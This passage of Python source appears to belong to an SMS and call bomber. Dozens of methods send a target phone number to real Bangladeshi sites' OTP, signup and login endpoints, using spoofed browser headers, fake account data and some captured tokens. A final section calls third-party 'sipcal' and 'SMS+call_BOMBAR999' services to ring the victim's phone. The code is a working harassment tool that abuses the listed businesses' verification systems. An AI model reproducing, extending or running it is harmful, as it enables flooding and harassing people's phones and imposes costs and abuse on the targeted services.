            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://bikroy.com', 'pragma': 'no-cache', 'referer': 'https://bikroy.com/forgot-password.html', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-csrf-token': 'IjA4MzlhOGEzM2FmNWY0Yzg0ZmNlMDA5NjQ4M2IxYzdhMzE5ODZmY2Ii.alNphg.KU9Jm0fNtI9-aJZpFfViaKNDRQA', 'x-page-rid': 'a19f4b262815d8ae-DAC-3eaac398aea'},
            body_type='JSON',
            body_data=None,
            body_json='{"email_or_phone":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_156(self):
        url = "https://mybdjobsorchestrator.bdjobs.com/api/CreateAccountOrchestrator/CreateAccount"
        return await self._execute_dex_api(
            'API172 - Mybdjobsorchestrator OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://mybdjobs.bdjobs.com', 'pragma': 'no-cache', 'referer': 'https://mybdjobs.bdjobs.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"firstName":"{randomName}","lastName":"","gender":"M","email":"{randomEmail}","userName":"{phone}","password":"Rakib12345@","confirmPassword":"Rakib12345@","status":0,"mobile":"{phone}","workAreaCategory":4,"createdFrom":0,"createdAt":"2026-07-12T16:19:48.702Z","decodeId":"","catTypeId":1,"userNameType":"mobile","disabilityId":"","deviceTypeId":0,"countryCode":"88","socialMediaId":"","socialMediaName":"","socialMediaTimestamp":"2026-07-12T16:19:48.702Z","ttcId":"","gradeId":"","knownBy":"","isTtc":false,"trainingCenterName":"","trainingDistrict":"","queryString":"","campaignId":0,"campaignSource":"","campaignReferer":"","isFromSocialMedia":false,"isActive":0,"useType":"","uNtype":0}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_157(self):
        url = "https://host.proiojon.com/api/v1/auth/login"
        return await self._execute_dex_api(
            'API173 - Host OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'latitude': '0', 'longitude': '0', 'ngrok-skip-browser-warning': 'true', 'origin': 'https://proiojon.com', 'pragma': 'no-cache', 'referer': 'https://proiojon.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-localization': 'en', 'x-software-id': '33571750'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}","login_type":"otp","type":"phone","guest_id":"109734"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_158(self):
        url = "https://host.proiojon.com/api/v1/auth/sign-up"
        return await self._execute_dex_api(
            'API174 - Host OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'latitude': '0', 'longitude': '0', 'ngrok-skip-browser-warning': 'true', 'origin': 'https://proiojon.com', 'pragma': 'no-cache', 'referer': 'https://proiojon.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-localization': 'en', 'x-software-id': '33571750'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{randomName}12","email":"{randomEmail}","phone":"{phone}","password":"Rakib12345","confirm_password":"Rakib12345","ref_code":"","guest_id":"109734"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_159(self):
        url = "https://foodaholic.com.bd/api/v1/auth/sign-up"
        return await self._execute_dex_api(
            'API175 - Foodaholic OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer null', 'cache-control': 'no-cache', 'content-type': 'application/json; charset=UTF-8', 'origin': 'https://app.foodaholic.com.bd', 'pragma': 'no-cache', 'referer': 'https://app.foodaholic.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-localization': 'en'},
            body_type='JSON',
            body_data=None,
            body_json='{"f_name":"{randomName}","l_name":"{randomName}","phone":"+880{phone}","email":"{randomName}12@gmail.com","password":"Rakib12345","ref_code":""}',
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_160(self):
        url = "https://app.eonbazar.com/api/v2/auth/login"
        return await self._execute_dex_api(
            'API176 - App OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'carttoken': '6c2f5732-65f7-461d-be7e-5dc887af6d37', 'content-type': 'application/json', 'origin': 'https://eonbazar.com', 'pragma': 'no-cache', 'referer': 'https://eonbazar.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"method":"otp","mobile":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_161(self):
        url = "https://cms.beautybooth.com.bd/api/v2/auth/register-new"
        return await self._execute_dex_api(
            'API177 - Cms OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://beautybooth.com.bd', 'pragma': 'no-cache', 'referer': 'https://beautybooth.com.bd/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"value":"{phone}","type":"phone","token":13,"signature":819}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_162(self):
        url = "https://dressup.com.bd/wp-admin/admin-ajax.php"
        return await self._execute_dex_api(
            'API178 - Dressup OTP',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'origin': 'https://dressup.com.bd', 'pragma': 'no-cache', 'referer': 'https://dressup.com.bd/?login=true&redirect_to&page=1', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'x-requested-with': 'XMLHttpRequest'},
            body_type='FORM_DATA',
            body_data={'digt_countrycode': '+880', 'phone': '{phone}', 'email': '{randomName}12@gmail.com', 'digits_process_register': '1', 'instance_id': '85934478b81bbdc8e78f85d4c69c6c03', 'optional_data': 'optional_data', 'action': 'digits_forms_ajax', 'type': 'register', 'digits': '1', 'digits_redirect_page': '//dressup.com.bd/?redirect_to&page=1', 'digits_form': 'b40acae45d', '_wp_http_referer': '/?login=true&redirect_to&page=1'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_163(self):
        url = "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn"
        return await self._execute_dex_api(
            'API179 - Api OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://ghoorilearning.com', 'pragma': 'no-cache', 'referer': 'https://ghoorilearning.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile_no":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_164(self):
        url = "https://www.khaasfood.com/api/auth/request-otp"
        return await self._execute_dex_api(
            'API180 - Khaasfood OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.khaasfood.com', 'pragma': 'no-cache', 'referer': 'https://www.khaasfood.com/wp-admin/admin-ajax.php', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"username":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_165(self):
        url = "https://api.sumashtech.com/api/check-user-exists"
        return await self._execute_dex_api(
            'API181 - Api OTP',
            url,
            method='POST',
            headers={'Referer': 'https://www.sumashtech.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36', 'Content-Type': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone_number":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_166(self):
        url = "https://doctorlivebd.com/api/patient/auth/sendotp"
        return await self._execute_dex_api(
            'API182 - Doctorlivebd OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'okhttp/4.10.0'},
            body_type='FORM_DATA',
            body_data={'country_code': '880', 'mobile': '{phone}', 'token': 'eFc7gTLlT6mcyt9BCjjIix:APA91bEYHswba6-iqFOQPbyn3_BOjMnwSBmRrS1nHVrS0UmadVBI4nZ6YpRGO_8yN-3H9qCMkWo8mEkbMMLkXgQvPC26o9k6w0X-RtQfq-HMLHWry3uhHLY'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_167(self):
        url = "https://medai-app.medaicloud.live/api/v1/accounts/user/continue_with_phone"
        return await self._execute_dex_api(
            'API183 - Medai-app OTP',
            url,
            method='POST',
            headers={'user-agent': 'Dart/3.3 (dart:io)', 'content-type': 'application/json; charset=utf-8', 'accept': 'application/json'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}","user_type":"patient"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_168(self):
        url = "https://bb-api.bohubrihi.com/public/activity/otp"
        return await self._execute_dex_api(
            'API184 - Bb-api OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer undefined', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://bohubrihi.com', 'pragma': 'no-cache', 'referer': 'https://bohubrihi.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}","intent":"login"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_169(self):
        url = "https://backend.timezonebd.com/api/v1/user/otp-login"
        return await self._execute_dex_api(
            'API185 - Backend OTP',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/json', 'Origin': 'https://timezonebd.com', 'Pragma': 'no-cache', 'Referer': 'https://timezonebd.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phone":"{phone}"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_170(self):
        url = "https://backend.sailor.clothing/api/v2/auth/signup"
        return await self._execute_dex_api(
            'API186 - Backend OTP',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer 8341765|FxwoYMjHhpCK4hFDy8Guxy2osnhrAvAgCgmavVaM', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://sailor.clothing', 'pragma': 'no-cache', 'referer': 'https://sailor.clothing/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"country_code":"BD","phone":"{phone}","email":"{randomName}12@gmail.com","password":"{randomName}12","password_confirmation":"{randomName}12"}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_171(self):
        url = "https://api.ecommerce.esquireelectronicsltd.com/api/otp/generate-otp"
        return await self._execute_dex_api(
            'API187 - Api OTP',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Cache-Control': 'no-cache', 'Content-Type': 'application/json', 'Origin': 'https://www.esquireelectronicsltd.com', 'Pragma': 'no-cache', 'Referer': 'https://www.esquireelectronicsltd.com/', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"phoneNo":"{phone}"}',
            phone_format='AS_IS',
        )

    # Call APIs (extracted cleanly from dex_extract/classes.dex)

    @smart_api
    async def api_dex_call_1(self):
        url = "https://w8team.top/api/sipcal/call1.php?number={phone}"
        return await self._execute_dex_api(
            'W8Team sipcal call1',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_call_2(self):
        url = "https://api.paglahost.shop/SMS+call_BOMBAR999/index.php?password=xapk200&phone={phone}"
        return await self._execute_dex_api(
            'Paglahost SMS+call BOMBAR999',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_call_3(self):
        url = "https://rakabro.devbd.my.id/api.php?key=VipUser01&number={phone}"
        return await self._execute_dex_api(
            'Rakabro devbd',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_call_4(self):
        url = "https://sipcal1.onrender.com/call_random_user?num={phone}"
        return await self._execute_dex_api(
            'sipcal1 onrender',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_call_5(self):
        url = "https://sip1.onrender.com/call_random_user?num={phone}"
        return await self._execute_dex_api(
            'sip1 onrender',
            url,
            method='GET',
            headers={},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )
